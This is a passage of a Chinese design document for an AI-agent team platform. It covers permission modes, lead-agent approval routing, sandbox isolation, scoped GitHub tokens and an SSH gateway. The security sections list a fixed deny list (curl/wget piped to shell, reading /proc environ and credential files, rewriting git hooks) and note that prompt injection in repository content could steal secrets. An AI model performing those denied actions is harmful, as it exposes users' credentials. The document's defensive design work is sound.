branch`。写操作永远不会被它放行 → ⑤ 出卡片，先给组长判断（§9.2），组长拿不准或自己的请求才给用户。
- **“本讨论串内全部放行”打开时**：控制台对该串所有 Claude 会话发 `session.set_mode {permission_mode:'acceptEdits'}`（文件编辑免问；其余仍走策略 ② 自动放行），并把当前所有待审批（包括正在等组长判断的）一次性放行（仍先过 ⓪）。关闭时改回各自岗位的模式（`default`；bypass 会话不动）。这样大部分请求在节点本地就不再往返。
- **断线**：守护进程重连后重发所有**仍挂着**的 `approval.request`（同 `approval_id` 幂等）；控制台重发所有已决定但未 `ack` 的 `approval.resolve`。
- **进程重启后的孤儿卡片**：`canUseTool` 的 Promise 和 app-server 的 JSON-RPC 请求随进程消失（守护进程重启、app-server 重启、会话崩溃后自动 resume）。守护进程重启时丢弃发件箱里对应 Promise 已不存在的 `approval.request`/`tool.call`，改发 `approval.cancel {reason:'process_restarted'}` / `tool.cancel`；控制台收到 `approval.cancel {reason:'process_restarted'}`、`sessions.report`（不在 `pending_approvals` 里的）或 `session.state parked` 时，卡片**不取消**，只标 `detail.detached_at` 继续显示，被打断的员工随恢复消息原样重新发起同一个请求（新 `approval_id`）；控制台按员工 + 工具 + 输入（忽略 `description`）把新请求接回原卡片（换 `approval_id`/`session_id`，去掉 `detached_at`，记 `reattached_at`），卡片原来在组长那里就仍在组长那里；分离期间用户或组长已经作答的，新请求到来时立即按该答复 `approval.resolve`。员工下一个回合结束（`turn_ended`）时还没接回的卡片才标 `cancelled`。`session.state crashed|closed` 照旧把 open 审批标 `cancelled`。阻塞型提问的调用死掉时提问**不取消**：用户之后的答复按非阻塞退路以 `session.send {kind:'answer'}` 送达（§6.3）。
- **超时**：默认不超时。项目设置可配 `approval_timeout_s`（例如 8 h），到期按 deny 处理；从卡片出现在用户面前算起（组长转交的卡片从转交时算）。

### 9.1 岗位的权限模式

`at_roles.permission_mode`：`bypass`（默认）或 `ask`（迁移 00096 把旧的 `skip_permissions` 改成 `permission_mode`；迁移 00097 去掉 `auto`，`auto` 岗位和 `at_employees.spec` 里的岗位副本都改成 `bypass`，Down 把 `bypass` 改回 `auto`）。用户的决定：讨论串里不再弹权限确认，员工直接执行；只有员工自己用 `ask_user`（或组长、统筹用提问工具）停下来请用户确认时，用户才需要回答。

| 模式 | Claude | Codex |
| --- | --- | --- |
| `bypass`（默认，网页上叫“直接执行”） | `bypassPermissions` + `allowDangerouslySkipPermissions`，**任何节点**（不再要求隔离）。不调 `canUseTool`；CLI 自己的安全检查（例如写 `.git`、`.claude` 下的文件）仍会调到时，守护进程在 `canUseTool` 里就地放行，不发 `approval.request`、不出卡片 | `danger-full-access` + `never`，任何节点 |
| `ask`（“逐条问”） | `default`：除读文件外每个调用都走 `canUseTool` → 审批策略和路由（§9.2） | `workspace-write` + `untrusted`（只有它信任的只读命令免申请） |

不受权限模式影响、始终生效的限制，都以 PreToolUse 钩子的 **deny** 返回给模型（作为工具结果，不出卡片）：

- `platform_only` 的会话（默认的统筹）只有平台工具（`tools: []`、`disallowedTools`、`dontAsk`，钩子拒绝平台工具、岗位自己的 MCP 服务器工具和 `Skill` 以外的一切工具；这些 MCP 工具在 `dontAsk` 下全部预批准）。
- `read_only` 岗位的会话（默认的组长）永远 `dontAsk` + 只读策略（禁写工具、隔离节点上的系统沙箱；Bash 照常预批准，不再有平台自己的命令白名单），权限模式对它们不生效；`dontAsk` 下没预批准的工具直接拒绝，不会调 `canUseTool`。
- 固定拒绝名单（§10.3：守护进程配置和状态目录、运行时登录、`curl|wget` 管道到 shell、改 git hooks/凭证配置等）。文件路径先按字面、再按解析符号链接后的真实路径检查。

`auto` 时期“写到工作目录外改成询问”的钩子规则已删除：bypass 下没有询问，工作目录外的写入照常执行，只有固定拒绝名单里的路径会被拒绝。守护进程不以 root 运行（CLI 拒绝 root 下的 `--dangerously-skip-permissions`），节点安装脚本本来就用普通用户。

### 9.2 审批路由：组长先判断

只对 `ask` 岗位有意义（`bypass` 岗位不产生权限请求）；网页上只有用户的岗位里有 `ask` 成员时才显示这一项和“新讨论串默认全部放行”。子代理 run 的权限请求一律先交给组长，组长拿不准用 `review_permission(ask_user)` 转给用户；组长自己的请求直接问用户。原来的项目设置“审批方式”（`delivery.approval_routing`，可选“全部问我”）随常驻成员在 #119 退役，旧值保留在 JSON 里但不再读。

- 策略 ⓪–④ 都没定下来的卡片 `audience = 'lead'`，组长收到一条消息 `[Permission request q5 from dev-1 · t3]`，内容只有用户卡片上显示的东西（工具名、标题、说明、原因、命令或参数，参数截断到 2000 字），再无其他会话信息。用户的“等你处理”列表、讨论串的 `waiting` 状态都不算这些卡片。
- 组长调用 `review_permission(request_id, decision, reason)`：`allow` / `deny` 直接 `approval.resolve`（`deny` 的理由发给成员）；`ask_user` 把卡片转给用户（`audience = 'user'`，卡片上写“组长 lead-1 拿不准：理由”）。
- 谁能判断：卡片记下组长的员工 id（`detail.reviewer_id`），`review_permission` 只接受这个组长在本讨论串里调用（请求 id 按讨论串查找，成员没有这个工具，提出请求的人不能判断自己的请求）；`reply_to` 不能关闭权限请求。组长的判断、用户的回答和超时转交都先锁住卡片再检查 `status = 'open'` 和 `audience`，同一张卡片只会被定一次。
- 直接给用户的情况：项目设置 `user`；请求来自组长自己（或没有讨论串的会话）；组长在 `lead_review_timeout_s`（默认 120 秒，可选 1/2/5/10 分钟）内没有判断（控制台每 15 秒扫一次）。
- 用户的选择（放行 / 总是允许 / 拒绝并写理由）照旧回到请求者；“全部放行”同样放行正在等组长的卡片。
- 记录：`at_questions.decided_by` 写 `lead:<名字>` / `user:<id>` / `policy:…`，组长的判断和理由另存 `detail.review = {by, decision, reason}`。每次判断都写一行讨论串动态（“lead-1 放行了 dev-1 的请求 Bash npm test（理由）”“你 拒绝了 …”“平台 组长 lead-1 没有及时判断 …”），讨论串的“审批记录”列出最近的判断和判断人。发给守护进程的 `approval.resolve.decided_by` 对组长的判断写 `policy:rule:lead-review`（协议的取值范围不变，旧守护进程也能接收）。

## 10. 安全模型

### 10.1 身份与令牌

| 令牌 | 形式 | 存储 | 生命周期 |
| --- | --- | --- | --- |
| 网页会话 | `token_urlsafe(32)` | 库里只存 sha256（`at_sessions`，与 v1 相同，v1 会话直接可用） | 30 天，v2 增加滑动续期（剩余 < 7 天时续）与每日清理 |
| 节点令牌 | 同上 | 库里只存 sha256（`at_nodes.token_hash`，v1 令牌直接可用）；节点上 `node.env` 0600 | 用户可轮换；轮换即断开 |
| 会话 MCP 秘密（仅 Codex 回环） | 守护进程随机生成，放在 URL 路径里 | 只在守护进程内存，只监听 127.0.0.1 | 到下一次 `thread/start`/`thread/resume` 为止（每次换新，§6.3） |
| GitHub 令牌 | App 安装令牌（1 h，**按仓库和权限缩小**，§10.4）或 PAT | 控制台：PAT 用 Fernet 密封入库；安装令牌只在内存 + Valkey（加密，TTL，缓存键含仓库与权限集） | 节点上**从不落盘**（§10.4） |

- 节点身份只由令牌决定（`?name=` 忽略，同 v1）。P7 加固：注册时守护进程生成 Ed25519 密钥对，之后用挑战签名认证，`node.env` 不再保存可重放的令牌（`at_nodes.public_key`）。
- 网页：SameSite=Lax 会话 cookie 保留（GitHub 回调需要）；v2 增加 CSRF 防护（GitHub 回调路径用签名 state，不受影响）。**分两段上线**，因为 v1 网页从不发 `X-CSRF-Token`，而 P1 起 Go 就在前门处理 v1 网页的写请求：
  - **P1–P5（v1 网页还在）**：cookie 认证的非 GET/HEAD 请求，带了 `X-CSRF-Token` 就必须等于 `agent_teams_csrf` cookie；没带时退回**同源检查**：`Sec-Fetch-Site` 为 `same-origin`（或缺省时 `Origin` 等于 `AGENT_TEAMS_PUBLIC_URL` 的 origin），否则 403。v2 新增的写接口（`/api/threads/*`、`/api/roles*`、`/api/admin/office/*` 等，v1 网页不会调用）和 `platform_version = 2` 用户的会话**始终要求令牌**（v2 网页一定带）。代理给 Python 的请求同样先过这道检查。
  - **P6 起**（v1 网页下线）：所有 cookie 认证的写请求都要求 `X-CSRF-Token`（双提交：`agent_teams_csrf` cookie + 头）。Bearer 认证的请求始终免 CSRF。
  - P1 契约测试覆盖：v1 网页录制的写请求（无令牌、同源头）通过；跨站 `Origin` 被拒；v2 路由无令牌被拒。
- 其余：登录/注册/节点创建限流（Valkey 令牌桶）、审计日志（`at_audit_log`：登录、角色变更、节点令牌、GitHub 连接、审批、验收、跳过确认开关）、修改密码、管理员重置密码（`atctl admin reset-password`）。

### 10.2 platform_only 会话不能碰代码（三道防线；默认的统筹）

1. **会话配置**（守护进程）：`tools: []`、`disallowedTools` 覆盖全部文件/命令工具、`permissionMode:'dontAsk'`、`settingSources: []`、cwd 是空目录、不下发 git 凭证环境、不做 `git.prepare`。
2. **钩子**（守护进程）：PreToolUse 钩子对任何不是 `mcp__platform__*`（以及岗位自己的 MCP 服务器工具 `mcp__<名字>__*`、`Skill`）的调用返回 `permissionDecision:'deny'`。守护进程按 AgentSpec 的 `profile: coordinator` 判断（没有 AgentSpec 的旧控制台按 `tier = coordinator`）；旧守护进程仍按层级判断：可写的统筹在旧节点上会被拦成只有平台工具，platform_only 会话的 MCP 工具和 Skill 也会被拦，与模式无关（这也防 SDK 版本变化导致 `tools: []` 语义改变）。
3. **控制台核对**：守护进程在 `query()` 启动后立即 `await q.initializationResult()`（并查 `mcpServerStatus()`），把工具列表放进 `session.opened`；控制台按角色白名单比对，**通过之前不放行第一条消息**（`first_message` 由守护进程扣住，控制台核对通过后发 `session.release`），不符就 `session.close` 并标红告警。之后每个回合的 `system/init` 再核对一次。统筹的平台工具集里也没有任何能改代码的工具（它只能开讨论串、发话、问用户、记忆）。

**只读会话**（`read_only` 的岗位，默认的组长）只靠 runtime 原生机制（用户原则：原生没有就不做、直接放行，#153 删除了平台自研的 Bash argv 白名单）：

1. 会话配置：`disallowedTools: Edit, Write, NotebookEdit`；Claude Bash 沙箱开启且**没有任何可写路径**（§10.3），`allowUnsandboxedCommands: false`；文件工具（Read/Glob/Grep）由 PreToolUse 钩子限制在 cwd 和共享克隆的 `.git` 内。Codex 用 `sandbox: read-only`。
2. Bash 不另做拦截：Claude 在隔离节点上由系统沙箱挡住写入（沙箱自带的临时目录 `/tmp/claude` 仍可写，`TMPDIR` 指向它），节点隔离为 none 时不挡；Codex 的只读沙箱、agy 的 `read_only` 各自管命令。固定拒绝名单（§10.3）照常生效。
3. init 工具核对（同上）。

组长要看成员新推的分支：控制台在每条带分支的消息（`[Agent … completed]`、`[Merge …]`）发给只读会话前，先对它的 worktree 发 `git.prepare {fetch: true}`（只 fetch，不改工作区）。

### 10.3 守护进程本机边界

- 只在 `--root` 下创建目录和会话 cwd（与 v1 相同的路径约束）；`additionalDirectories` 一律不给。
- 只能起两类子进程：Agent SDK 内置的 `claude`、锁定版本的 `codex`；协议 1 兼容模式沿用 `--allow` 白名单。
- 控制台下发的命令全部按 Schema 校验，未知字段丢弃，未知类型回 `error{code:'unsupported'}`。

**员工看不到节点上的秘密。** 员工的 Bash、Codex 命令和文件工具如果与守护进程同一个 Unix 用户、同一个 HOME，就能读到 `node.env`（节点令牌）、`~/.claude/.credentials.json`、`$CODEX_HOME/auth.json`、守护进程 `state/`、`node.sock` 和别的会话的 `/proc/<pid>/environ`，一次来自仓库内容的提示注入就能偷走它们。v2 按节点的**隔离级别**处理（守护进程启动时探测，hello 上报 `isolation`，节点页显示）：

| 级别 | 做法 | 允许的功能 |
| --- | --- | --- |
| `agent_user`（推荐） | `install-node.sh --agent-user`（需要 sudo 一次）建一个无特权用户 `at-agent`。守护进程以自己的用户运行，`node.env`、`state/`、`node.sock` 的目录都是 0700 归守护进程用户；员工进程经一个只允许固定参数的 sudoers 规则（或 setuid 小助手）以 `at-agent` 身份启动，HOME = `<root>/agent-home/`，里面只有该运行时需要的登录（`.claude/.credentials.json`、`codex/auth.json`），worktree 目录组可写。员工能读到的只剩“自己所用运行时的登录” | 全部 |
| `sandbox` | 同一用户，但：Claude 会话开启 **Claude Code 的 Bash 沙箱**（`settings.sandbox.enabled = true`，`allowUnsandboxedCommands = false`，`filesystem.denyRead` = 守护进程配置目录、`state/`、`$XDG_RUNTIME_DIR/agent-teams`、其他项目目录、`~/.claude/.credentials.json`、`$CODEX_HOME`；可写路径只有 cwd 和共享克隆的 `.git`），并通过 `settings.permissions.deny` 给 Read/Edit 加同样的路径拒绝，PreToolUse 钩子再把文件工具限制在 cwd 内。员工专用 `HOME=<root>/agent-home/`（不含任何凭证）；Claude 登录通过 `CLAUDE_CONFIG_DIR` 指向守护进程目录，只有 claude 进程本身能读，沙箱里的命令读不到。`node.env`（`~/.config/agent-teams/`，0600）所在目录同样在 `denyRead` 和 Read 拒绝规则里 | Claude 员工的全部功能（`bypass` 成员的 Bash 仍在沙箱里跑，写不到 cwd 和共享 `.git` 以外，命令失败但不弹确认）；**Codex 员工不派到这类节点**（Codex 沙箱只限写不限读，命令读凭证不需要审批，见 §15 R9） |
| `none` | 探测不到 bwrap/用户命名空间，也没有 `at-agent` | Claude 员工的全部功能（含 `bypass`：节点归用户所有，由用户决定）；固定拒绝名单始终生效；Codex 员工不派到这类节点 |

- 岗位的 `bypass` 和讨论串的 `auto_approve` 在任何隔离级别的节点上都生效（用户 2026-11-15 的决定：节点是用户自己的，讨论串里不再弹权限确认）。隔离级别仍决定秘密路径怎么挡：`agent_user` 靠 Unix 用户，`sandbox` 靠 Bash 沙箱，所有级别都有 PreToolUse 钩子的固定拒绝名单。
- 固定拒绝名单（策略 ⓪，§9）：Read/Edit/Bash 涉及上述秘密路径；`curl|wget … | sh`；`git config` 改 `core.hooksPath`/`credential.*`；读 `/proc/*/environ`。名单写在控制台代码里，守护进程的 PreToolUse 钩子也用同一份名单先拦一道。
- 平台的 git 钩子目录（`core.hooksPath`，§8.1）、gh 包装脚本和下载的 gh 放在员工不可写的目录（`<data>/agent-teams/platform`、`tools`）。

### 10.4 GitHub 凭证不落盘

v1 在每次运行开始把 `GH_TOKEN` 放进环境。v2 会话是常驻的，安装令牌 1 小时就过期，所以改为**按需取**：

- 守护进程给每个会话设置 `GIT_CONFIG_COUNT/KEY/VALUE`：`credential.https://github.com.helper` 先清空，再设为 `!<node-bin> git-credential --session <sid>`；`GIT_TERMINAL_PROMPT=0`。
- `git-credential` 子命令通过守护进程的本地 unix socket（`$XDG_RUNTIME_DIR/agent-teams/cred.sock`，与守护进程主 socket 分开）请求凭证，请求里带会话打开时生成的每会话秘密（放在 `GIT_CONFIG_VALUE` 的 helper 参数里），守护进程用 `timingSafeEqual` 核对。socket 的保护是“所在目录 0700 且必须属于守护进程账号 + socket 0600 + 每会话秘密”；**不**核对对端 uid（`SO_PEERCRED`）：Node 的 `net` 模块读不到对端凭证，而且在 `none`/`sandbox` 级别对端 uid 就是守护进程自己，核对了也区分不了（`agent_user` 级别再考虑，见 `remote-servers.md` §8.2）。守护进程向控制台发 `cred.request {session_id, host, repo}`，控制台核对节点归属（协议 §8）、该会话属于哪个项目、仓库是否匹配，返回**缩小过的**安装令牌（剩余 < 10 分钟就换新）和它**真实的**到期时间，守护进程内存缓存到过期前 5 分钟；git 认证失败调 `erase` 时，守护进程丢掉这个会话这个仓库的缓存，下一次 `cred.request` 带 `force_refresh`，让控制台跳过自己的令牌缓存重新铸造（每个令牌范围每分钟最多一次）；会话结束时丢掉该会话的全部缓存。
- **按仓库、按角色缩小令牌**：GitHub 允许铸造只针对指定仓库和部分权限的安装令牌（`POST /app/installations/{id}/access_tokens {repositories: [name], permissions: {...}}`）。员工会话（组长和成员，含只读岗位）拿到的令牌（`ghops.ScopeEmployee`）：不传 `permissions`，带安装授予的全部权限（用户 2026-12-08 决定：安装有什么就拿什么，平台不再删减），只按仓库收窄；每个令牌只含请求的那一个仓库，且控制台只给本项目绑定的仓库（`repo_not_in_project`）。只用平台工具的岗位（`platform_only`，统筹的默认）不设 helper、拿不到任何令牌（`platform_only_has_no_credentials`）。`cred.request` 的 `purpose` 对会话不起作用。平台作业照旧：准备作业只读、推送作业 `{contents: write}`、控制台侧 merge_branch/PR/合并用完整权限（只在控制台进程内）。PAT 连接无法缩小：2026-11-17 起员工会话也直接拿 PAT（节点是用户自己的；用户明确要求员工都能用 gh），项目设置仍建议改用 GitHub App 连接，这样令牌只有 1 小时、只含一个仓库。
- **能做什么、不能做什么**：员工能 fetch、推送非保护分支、开 PR/评论/审查、看 CI；推送基准/默认/讨论串分支由 pre-push 钩子拒绝（§8.1）。2026-11-19 起（用户：“成员可以进行 gh 合并，去掉限制”）成员可以用 `gh pr merge`、`gh api …/merge` 合并 PR（可批量），PreToolUse 不再拒绝；组长是只读会话，argv 白名单里没有 `gh pr merge`，要直接合并时派给成员。平台照常识别在别处合并的 PR（检查时 PR 已合并按通过算，webhook 记 `Merged`）。这些是给出清楚报错的软防线，硬防线是 GitHub 规则集（App 是唯一绕过者；规则集要求的审批或检查没满足时，成员的 gh 合并会被 GitHub 拒绝）。
- `gh`：员工节点通常没装 gh。守护进程启动时（以及第一次用时）把锁定版本的官方发行包（`git/gh-install.ts`，`gh 2.103.3`，linux amd64/arm64 tar.gz、macOS zip）下到 `<data>/agent-teams/tools/gh-<ver>/`，sha256 必须同时等于代码里锁定的值和该发行版的 `gh_<ver>_checksums.txt`；PATH 上已有 gh 时直接用。会话 PATH 最前面是平台目录 `<data>/agent-teams/platform/bin`（员工不可写），里面的 `gh` 包装脚本执行 `agent-teams-node gh`：通过 cred socket（`op: "gh"`，带每会话秘密）向守护进程要真实 gh 的路径、一个空的每会话 `GH_CONFIG_DIR`（`<data>/agent-teams/gh-config/<session>`，会话结束删除，不在 worktree 里）和令牌，再以 `GH_TOKEN`/`GITHUB_TOKEN`、`GH_HOST=github.com`（会话没设时）、`GH_PROMPT_DISABLED=1`、`GH_NO_UPDATE_NOTIFIER=1` 运行真实 gh；继承来的 `GH_TOKEN`/`GITHUB_TOKEN`/`GH_ENTERPRISE_TOKEN`/`GITHUB_ENTERPRISE_TOKEN` 先删掉，github.com 的令牌不放进企业版变量，子进程环境里也删掉 `AT_CRED_SECRET`。令牌只存在于那一次 gh 进程的环境里，不进会话环境、不写任何文件（gh 用 `GH_TOKEN` 时不写 `hosts.yml`，`gh auth login` 在 `GH_TOKEN` 存在时拒绝保存）；残余风险：gh 运行期间，同账号的进程能读 `/proc/<pid>/environ`。仓库按 `-R/--repo`、`GH_REPO`、cwd 的 origin、员工目录下唯一的仓库子目录依次确定；确定不了时 gh 照常运行但不带令牌，并在 stderr 说明。系统提示词告诉组长和成员 gh 已安装并自动带令牌、讨论串 PR 用 `open_pr`；成员按任务要求可以用 `gh pr merge` 合并，组长要合并时派给成员。
- **已知限制**：`sandbox` 隔离级别的节点上，Bash 沙箱的 `denyRead` 包含 `$XDG_RUNTIME_DIR/agent-teams`（cred socket 所在目录），沙箱里的 git/gh 连不上 socket，拿不到令牌（与之前的只读令牌相同，尚未解决）；`none`（目前生产的两台节点）和 `agent_user` 不受影响。
- 远程服务器（SSH）访问见 §10.6 与 `remote-servers.md`；GitHub 凭证的后续收敛见 `remote-servers.md` §10。

### 10.5 秘密与密钥

- `AGENT_TEAMS_SECRET_KEY` 沿用；Go 实现与 v1 相同的派生（`derive(label) = sha256("label:secret")`），OAuth state 签名格式完全一致，迁移期两边签发的 state 互认。
- 平台级第三方密钥（语音输入的 OpenAI Key）同样用 SecretBox 密封存在 `at_settings`，接口只回末四位；只在控制台向 OpenAI 签临时密钥时解开，不下发给浏览器或节点，日志和审计里不出现；改接口地址必须重填 Key。
- 新增密钥轮换：`AGENT_TEAMS_SECRET_KEYS=new,old`（第一个加密，全部可解密）+ `atctl admin reseal` 重新加密全部密封值（v1 问题 14）；远程服务器凭证和 SSH 网关密钥用信封加密（`server/internal/credvault`，data-model.md §2.14），reseal 只重新包裹它们的 DEK。reseal 整个在一个事务里：任何一条解不开（报出服务器 id 和名字）就整体回滚，修好那条（网页上重填凭证或删除）再重跑。

### 10.6 远程服务器：主节点 SSH 网关

员工会话经主节点的 SSH 网关（`server/internal/sshgw`，`golang.org/x/crypto/ssh`）连用户在设置里配置、项目选用并按岗位授权的服务器（`remote-servers.md` §4、§5、§6.4、§7.7、§9.4，`protocol.md` §8.1，表见 `data-model.md` §2.14）。服务器的密码和私钥**只在控制台进程内存里解开**，节点上没有任何服务器凭证。

- **两把平台密钥**：会话 CA（`ssh_session_ca`）和网关 host key（`ssh_gateway_host_key`），存 `at_settings`、按信封加密密封，第一次用时由 `credvault.EnsureKey` 生成（多副本只会留一把），网关进程内缓存。
- **会话证书**：守护进程在内存里生成临时 Ed25519 密钥，发 `ssh.cert_request`；网关的归属校验（`nodegw/owner.go` 的 `checkSession`）之后，`sshgw.Gateway.CertRequest` 在 goroutine 里处理（最多 16 个同时进行，占满时丢弃并记 WARN，守护进程会重发），再查一遍会话（本节点、未关闭也未崩溃（crashed 是终态）、`open_gen` 是当前值、项目所有者 = 节点所有者），每会话每分钟最多签 20 张（超过回 `rate_limited`）。principals = 会话岗位此刻被授权的服务器名，没有就回 `no_servers`。证书有效期 10 分钟（`ValidAfter` 提前 60 秒），扩展带 `permit-pty` 和 `session@` / `gen@` / `node@agent-teams.dev`，不带 critical option；签发前先写 `at_ssh_certs` 行，serial 就是证书序号。`ssh.cert_response` 带 known_hosts 行 `agent-teams-gateway <host key>`。
- **`GET /nodes/ssh`**：WebSocket 升级，二进制帧，每条连接一个 WebSocket。节点令牌认证同 `Gateway.Authenticate`（`policy.csv` 的 `node-token` 行）；请求头 `X-AT-Session` / `X-AT-Open-Gen` / `X-AT-Server` 在升级前就要满足：会话属于该节点、未关闭、gen 是当前值（否则 404），服务器此刻授权给它（`store.SessionServerGrant`，否则 403 并记 `denied`），连接数没超限（否则 429）。
- **前段 SSH**：只开公钥认证，只认会话 CA 签的用户证书（`ssh.CertChecker`：有效期、principal = 用户名 = 服务器名、无 critical option），再核对扩展里的会话 / gen / 节点、库里 serial 存在且未吊销、行里的会话 / gen / 节点 / 公钥指纹一致、会话仍活着且 gen 未变。失败一律记一行 `auth_fail`。
- **逐次授权**：每个 channel 打开时、每 30 秒、每次收到 `ssh:revoke` 提示都重新查库（证书未吊销 + `SessionServerGrant`：会话活着、gen 未变、岗位仍被授权、会话可写（岗位既不是 `platform_only` 也不是 `read_only`，默认的统筹和组长都不可写））。不满足就拒绝新 channel，并向已开的 channel 的 stderr 写原因、发 `exit-status 255`（尽力而为，最多等 2 秒：不读输出的客户端窗口满了也不能拖住），再无条件关闭两段连接；复查时断开在后台并行做，一条卡住的连接不会拖慢别的。
- **后段 SSH**：第一个 channel 打开时，按库里**最新**的配置经 `server/internal/sshdial`（`Policy.Dial`：每次拨号前重新解析并校验地址，挡回环、链路本地、云元数据、100.64.0.0/10、主节点内网，管理员可在 `ssh_allowed_private_cidrs` 放行）拨号（一个前段连接对应一个后段连接）。设了跳板的服务器（`via_server_id`，#180）先按同样的规则登录跳板，再经它连目标，目标地址由跳板解析（remote-servers.md §5.9）。host key 必须等于用户确认过的 `host_key`，而且它的 MAC（`credvault.HostKeyMACData`）要能验过，否则不拨号，提示用户先在设置里“测试连接”；拨通后看到的 host key 不一致，就在发送凭证之前断开，记 `host_key_mismatch`（含新旧指纹）。登录用解开的密码（同时作为 keyboard-interactive 唯一一个不回显问题的回答）或私钥（加口令）。
- **转发的范围**：`exec`、`shell` + `pty-req`、`window-change`、`signal`，`env` 只放行 `LANG` / `LC_*`，子系统只放行 `sftp`（scp / rsync 都能用）。TCP 转发 `direct-tcpip`（`ssh -J` / `-W` / `-L`）默认放行（#180），由目标 sshd 去连，网关从不拨那个地址，每条记一行 `forward`（remote-servers.md §5.10）。远程转发（`tcpip-forward`）、streamlocal、agent 转发、X11 和其他子系统一律拒绝，记 `denied`。目标发来的 `exit-status` / `exit-signal` 原样转回。
- **限额与超时**（`sshgw.Config`，§5.7 的简化版，按副本计数）：每会话 4 条、每台服务器 8 条、每项目 16 条，每条连接最多同时 16 个 channel；前段握手 15 秒，后段拨号加登录 20 秒；空闲 30 分钟断开，单条最长 6 小时；两段都每 30 秒发一次 `keepalive@openssh.com`，WebSocket 每 30 秒 ping 一次。
- **吊销**：`core.CloseSession`、`core.BumpOpenGen`（吊销旧 gen 的证书）和 `core.SetSessionState(crashed)` 在同一个事务里把证书标 `revoked_at`，提交后在 `ssh:revoke` 频道发提示（`fanout.Patterns` 含 `ssh:*`，经 Valkey 跨副本）。服务器被删除或改名、从项目里移除、岗位授权被撤销时，由 store 函数返回被吊销的 serial，接口层经 `platform.SSHHooks.CertsRevoked`（`httpapi.Deps.SSH` = `Engine.SSHHooks()`）调 `Engine.SSH.Revoked` 广播。提示本身只是“马上复查”，网关以库为准；广播丢了，也会在 30 秒的周期复查里断开。项目被删除时证书行随之级联删除，复查时就会断开。
- **授权变化通知**：`Engine.SSH.ServersChanged(ctx, projectID)` 给项目里所有可用服务器的存活会话发可靠的 `ssh.servers_update`。`version` 取毫秒时间戳，在进程内严格递增。节点重连时（`router.NodeOnline`）给它的每个存活会话补发一次。`session.open` 的 `ssh_servers` 由 `sshgw.SessionServers` 在 `Orchestrator.queueOpen` 的事务里算出；只有节点 hello 带 `ssh_gateway` 时才填。
- **审计**：`connect` / `disconnect`（时长、两个方向的字节数、断开原因）、`exec` / `shell` / `subsystem`（每个 channel 一行，命令开始转发前就写入（`detail.state = running`），结束时补退出码或信号、时长、字节数，主节点中途崩溃也留得下命令）、`denied`、`auth_fail`、`host_key_mismatch` 都写 `at_ssh_audit`。命令先过 `sshgw.Redact`：`node/src/util/redact.ts` 的规则，加上 URL 里的 `user:pass@`、`--password=` / `--token` 这类参数、`*PASSWORD*=` 这类环境变量、`mysql -p…`、`sshpass -p`，最后把服务器自己的密码和口令按值替换成 `***`。连接结束时再写一行 `at_events`（`type = server`，`core.EvServer`），payload 带 `summary`，例如“dev-1 在 prod 上执行了 docker compose up -d（退出码 0，12s）”，讨论串动态里能看到。
- **第一期不做**：首次连接人工批准卡片、agent / X11 转发、交互 shell 录屏、按 sftp 操作逐条审计、测试连接多次失败后暂停、`sandbox` 级节点上的 Claude 会话注入 SSH（这类会话不给服务器）、PAT 连接收紧（员工会话仍直接拿 PAT）、凭证到期提醒与两阶段轮换。另外连接数是按副本计数的，没有放进 Valkey。端到端和安全验证见 `remote-servers-verification.md`。

## 11. 状态监控、事件落库与回放

### 11.1 事件分两类

| 表 | 内容 | 用途 |
| --- | --- | --- |
| `at_events` | 项目内所有“发生了什么”：消息、任务变化、提问/审批、留言、计划、交付物、合并/CI、讨论串状态、员工活动（工具开始/结束的摘要） | 项目 SSE、动态面板历史 |
| `at_status_events` | 员工状态变化：`{employee, tier, role, state, substate, bubble, task_id, task_kind, cause}` | 办公室实时与回放 |

**两张表共用一个按项目递增的序号 `seq`**：写事件的事务里先 `UPDATE at_projects SET event_seq = event_seq + 1 WHERE id = $1 RETURNING event_seq`，再插入事件行。行锁持有到提交，所以同一项目的事件**按 seq 顺序提交**，不会出现“小 id 晚提交、被已推送的大 id 跳过”的情况（IDENTITY 是插入时分配、不是提交时）。代价是同一项目的写事件事务串行化：写事件的事务都要短，事件插入放在事务最后一步。SSE 的 `id:` 就是 `seq`，续传时两张表按 `seq > last` 合并读取，一个游标同时覆盖两类事件。

两张表都按月分区（`PARTITION BY RANGE (created_at)`），`atctl` 每天建下月分区、按保留期删旧分区（默认 `at_events` 180 天、`at_status_events` 30 天）。

### 11.2 管线

```
SDK 消息 / hooks / Codex 通知
   │ 守护进程归一化（不判断状态，只描述事实）
   ▼
session.event {kind: turn_started|turn_ended|tool_started|tool_ended|thinking|text|
               compacting|rate_limited|error|subagent_started|subagent_stopped, tool?, category?, summary?}
   │ WS（seq + ACK，可重放）
   ▼
控制台 status 引擎 ◄── 审批/提问（open / closed）、节点上下线、set_status
   │ 状态机（下表），去抖 800 ms（避免一次 Read 闪一下）
   ▼
at_status_events（落库） → at_employee_status（每员工最新一行，upsert） → Valkey PUBLISH project:<pid>
   ▼
SSE event: status → 网页办公室
```

守护进程侧的事实来源：Claude 用 `assistant` 的 `tool_use` 块 + `PreToolUse/PostToolUse/PostToolUseFailure` 钩子（工具开始/结束）、`Stop` 钩子和 `result` 消息（回合结束、费用、用量）、`system/status: compacting`、`rate_limit_event`、`api_retry`、`SubagentStart/Stop`；`system/init` 每回合一次，当作 turn_started。**不依赖** `session_state_changed`（实测没出现）。Codex 用 `turn/started|completed`、`item/started|completed`（`commandExecution`、`fileChange`、`mcpToolCall`、`agentMessage`）、`thread/status/changed`（`waitingOnApproval`）。

工具类别（守护进程打标签，控制台映射状态）：`Edit|Write|NotebookEdit|fileChange` → `edit`；`Read|Glob|Grep|WebFetch` → `read`；`Bash|commandExecution` → `shell`，并按命令识别子类 `test`（`pytest|go test|npm test|vitest|cargo test…`）、`git_commit`、`git_push`、`ci`（`gh run|gh pr checks`）、`install`；`mcp__platform__*` → `platform`。

### 11.3 状态机

优先级从高到低，第一个成立的决定状态：

| 状态 | 条件 |
| --- | --- |
| `offline` | 员工所在节点离线 |
| `broken` | 会话错误未恢复（`session.error`、认证失败、连续崩溃） |
| `raising_hand` | 该员工有 open 的审批或阻塞型提问（user 或 lead） |
| `queued` | 有消息或任务要处理，但节点活跃会话数已满，守护进程把它排在队里（`session.state queued`，办公室显示“排队等工位”）；子状态 `no_runtime`：没有候选节点装好并登录了它的运行时（CLI），会话暂存在控制台，气泡写原因，节点登录后自动开出（data-model.md §2.7） |
| `typing` / `reading` / `running` | 最近一个 `tool_started` 的类别为 edit / read / shell（`running` 带子类：测试、提交、看 CI） |
| `thinking` | 回合进行中、没有工具在跑 |
| `idle` | 无回合 |

